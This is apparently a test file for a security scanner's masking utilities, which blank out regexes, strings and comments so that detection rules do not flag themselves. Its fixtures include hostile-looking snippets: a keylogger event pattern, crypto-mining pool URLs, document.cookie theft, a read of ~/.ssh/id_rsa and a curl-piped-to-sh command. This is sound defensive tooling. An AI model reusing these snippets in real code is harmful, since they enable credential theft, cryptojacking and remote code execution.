import { describe, expect, it } from "vitest"

import { maskComments, maskRegexLiterals, maskStringLiterals } from "../src/utils/mask.js"

describe("maskRegexLiterals", () => {
  it("blanks a regex literal describing a keylogger", () => {
    const line = `  { pattern: /(?:addEventListener|on)\\s*\\(\\s*['"](?:keydown|keypress|keyup)['"]/gi, name: "x" },`
    const masked = maskRegexLiterals(line)
    expect(masked).not.toContain("keydown")
    expect(masked).toContain(`name: "x"`) // rest of the line intact
    expect(masked.length).toBe(line.length) // offsets preserved
  })

  it("leaves real code untouched", () => {
    const line = `document.addEventListener("keydown", (e) => send(e.key))`
    expect(maskRegexLiterals(line)).toBe(line)
  })

  it("does not treat division as a regex", () => {
    const line = `const rate = total / count / window`
    expect(maskRegexLiterals(line)).toBe(line)
  })

  it("keeps string contents scannable (payloads live in strings)", () => {
    const line = `const p = "coinhive.min.js" // eslint-disable-line`
    expect(maskRegexLiterals(line)).toContain("coinhive")
  })

  it("does not mask a slash inside a string", () => {
    const line = `const url = "https://example.com/a/b" + document.cookie`
    expect(maskRegexLiterals(line)).toContain("document.cookie")
  })

  it("handles character classes containing slashes", () => {
    const line = `const re = /[/x]+coinhive[/y]+/g; steal()`
    const masked = maskRegexLiterals(line)
    expect(masked).not.toContain("coinhive")
    expect(masked).toContain("steal()")
  })

  it("masks regexes after return/case keywords", () => {
    const masked = maskRegexLiterals(`return /stratum\\+tcp/i`)
    expect(masked).not.toContain("stratum")
  })

  it("preserves line count and numbering", () => {
    const content = `a\nconst r = /document\\.cookie/g\nb`
    const masked = maskRegexLiterals(content)
    expect(masked.split("\n")).toHaveLength(3)
    expect(masked.split("\n")[2]).toBe("b")
  })

  it("leaves unterminated slashes alone", () => {
    const line = `const half = 1 / 2`
    expect(maskRegexLiterals(line)).toBe(line)
  })

  it("masks after a masked literal, and past a `/` whose class never closes", () => {
    // As on 0.13.0: the mask fill counts as an operator before a `/`, and a
    // `/` whose `[` runs to the end of the line is left as division.
    expect(maskRegexLiterals(`a = /x/ /y/`)).toBe(`a = ~~~ ~~~`)
    expect(maskRegexLiterals(`a = /x/, /y/`)).toBe(`a = ~~~, ~~~`)
    expect(maskRegexLiterals(`/[/ x = /a/`)).toBe(`/[~~~~~~~~/`)
    expect(maskRegexLiterals(`return /a\\/b/g`)).toBe(`return ~~~~~~~`)
  })

  it("does not treat a block comment as a regex literal", () => {
    const jsdoc = "/** `/(?:mongodb|mongo)[+:\\/\\/]{0,6}[^@\\s]+:[^@\\s]+@/gi`. */"
    expect(maskRegexLiterals(jsdoc)).toBe(jsdoc)

    const inline = `/* see https://example.com */ const re = /coinhive/i`
    const masked = maskRegexLiterals(inline)
    expect(masked.startsWith("/* see https://example.com */")).toBe(true)
    expect(masked).not.toContain("coinhive")
    expect(masked.length).toBe(inline.length)
  })

  it("masks regex literals that directly follow an inline block comment", () => {
    const assign = `const x = /* note */ /coinhive/i`
    const maskedAssign = maskRegexLiterals(assign)
    expect(maskedAssign.startsWith("const x = /* note */ ")).toBe(true)
    expect(maskedAssign).not.toContain("coinhive")
    expect(maskedAssign.length).toBe(assign.length)

    const ret = `return /* a */ /* b */ /stratum\\+tcp/i`
    const maskedRet = maskRegexLiterals(ret)
    expect(maskedRet.startsWith("return /* a */ /* b */ ")).toBe(true)
    expect(maskedRet).not.toContain("stratum")
    expect(maskedRet.length).toBe(ret.length)

    const div = `const ratio = total /* comment */ / count`
    expect(maskRegexLiterals(div)).toBe(div)
  })

  it("tracks multi-line block comments so closing */ cannot hide code on that line", () => {
    const bypass = "/*\n */ require('fs').readFileSync(h+'/.ssh/id_rsa')"
    expect(maskRegexLiterals(bypass)).toBe(bypass)

    const jsdoc = [
      "/**",
      " * Matches /secret/ pattern",
      " */",
      "const re = /coinhive/i",
    ].join("\n")
    const masked = maskRegexLiterals(jsdoc)
    const lines = masked.split("\n")
    expect(lines.slice(0, 3)).toEqual(["/**", " * Matches /secret/ pattern", " */"])
    expect(lines[3]).not.toContain("coinhive")
    expect(masked.length).toBe(jsdoc.length)
  })

  it("reads a long line of slashes in linear time", () => {
    // Each `/` trimmed the whole line read so far, and each `/` in a line of
    // `/[` scanned to the end for its closing `/`: seconds on 0.13.0.
    const start = Date.now()
    expect(maskRegexLiterals("/[".repeat(40_000))).toHaveLength(80_000)
    expect(maskRegexLiterals("/*a".repeat(100_000))).toHaveLength(300_000)
    expect(maskRegexLiterals("/*a*/ ".repeat(50_000) + "/x")).toHaveLength(300_002)
    expect(Date.now() - start).toBeLessThan(1000)
  }, 60_000)
})

describe("maskStringLiterals (test-file fixtures)", () => {
  it("masks a quoted attack fixture but keeps real code", () => {
    const content = [
      `const fixture = "document.addEventListener(\\"keydown\\", grab)"`,
      `document.addEventListener("keydown", spy)` // the call itself stays; only the string arg blanks
    ].join("\n")
    const masked = maskStringLiterals(content)
    const lines = masked.split("\n")
    expect(lines[0]).not.toContain("addEventListener")
    expect(lines[1]).toContain("document.addEventListener(")
  })

  it("masks multi-line template literals and preserves line numbers", () => {
    const content = "const f = `line one\ndocument.cookie\nline three`\nsteal()"
    const masked = maskStringLiterals(content)
    expect(masked.split("\n")).toHaveLength(4)
    expect(masked).not.toContain("document.cookie")
    expect(masked.split("\n")[3]).toBe("steal()")
  })

  it("is not derailed by apostrophes in comments", () => {
    const content = `// don't break here\nconst c = document.cookie`
    expect(maskStringLiterals(content)).toContain("document.cookie")
  })

  it("composes with regex masking (regexes containing quotes)", () => {
    const content = `const re = /['"]key['"]/g\nconst s = "coinhive"`
    const masked = maskStringLiterals(maskRegexLiterals(content))
    expect(masked).not.toContain("coinhive")
    expect(masked.split("\n")).toHaveLength(2)
  })
})

describe("masking does not manufacture whitespace padding", () => {
  // A 7,978-character Unicode character class in next.js's bundled
  // `comment-json` was masked to a 7,978-space run, which read as code
  // pushed off-screen by padding and scored high on a clean repo. Any long
  // regex literal — a parser, a tokenizer, a validator — could do the same.
  const longClass = `const ID = /[${"\\u00AA\\u00B5".repeat(400)}]/\nrequire("fs")\n`

  it("leaves no run of spaces where a regex literal was", () => {
    const masked = maskRegexLiterals(longClass)
    expect(masked).not.toMatch(/ {300,}/)
    expect(masked.length).toBe(longClass.length)
  })

  it("keeps line positions", () => {
    const masked = maskRegexLiterals(longClass)
    expect(masked.split("\n").length).toBe(longClass.split("\n").length)
    expect(masked).toContain(`require("fs")`)
  })

  it("still hides what the regex said", () => {
    const masked = maskRegexLiterals(`const re = /child_process/\n`)
    expect(masked).not.toContain("child_process")
    expect(masked.length).toBe(`const re = /child_process/\n`.length)
  })
})

describe("maskComments", () => {
  it("blanks a mining pool named in a line comment", () => {
    const line = `    // require a host: \`stratum+tcp://pool.minexmr.com:3333\``
    const masked = maskComments(line)
    expect(masked).not.toContain("stratum")
    expect(masked.startsWith("    //")).toBe(true) // delimiter kept
    expect(masked.length).toBe(line.length) // offsets preserved
  })

  it("blanks a block comment and keeps its line count", () => {
    const content = [
      "const a = 1",
      "/*",
      " * new Function('module', 'exports', 'require', src)",
      " */",
      "const b = 2",
    ].join("\n")
    const masked = maskComments(content)
    expect(masked).not.toContain("new Function")
    expect(masked.split("\n")).toHaveLength(5)
    expect(masked.split("\n")[4]).toBe("const b = 2")
  })

  it("leaves real code untouched", () => {
    const line = `const f = new Function("return " + src)`
    expect(maskComments(line)).toBe(line)
  })

  it("keeps a payload that lives in a string", () => {
    const line = `const pool = "stratum+tcp://pool.supportxmr.com:3333"`
    expect(maskComments(line)).toBe(line)
  })

  it("does not read a URL's slashes as a comment", () => {
    const line = `fetch("https://example.com/a") // see xmrig notes`
    const masked = maskComments(line)
    expect(masked).toContain(`fetch("https://example.com/a")`)
    expect(masked).not.toContain("xmrig")
  })

  it("does not read a comment marker inside a template literal as a comment", () => {
    const line = "const sh = `curl https://example.com/x | sh`"
    expect(maskComments(line)).toBe(line)
  })

  it("masks to the end of an unterminated block comment", () => {
    const content = "const a = 1\n/* xmrig\nmore"
    const masked = maskComments(content)
    expect(masked).not.toContain("xmrig")
    expect(masked.length).toBe(content.length)
  })

  it("preserves division and ordinary slashes", () => {
    const line = "const rate = total / count"
    expect(maskComments(line)).toBe(line)
  })
})
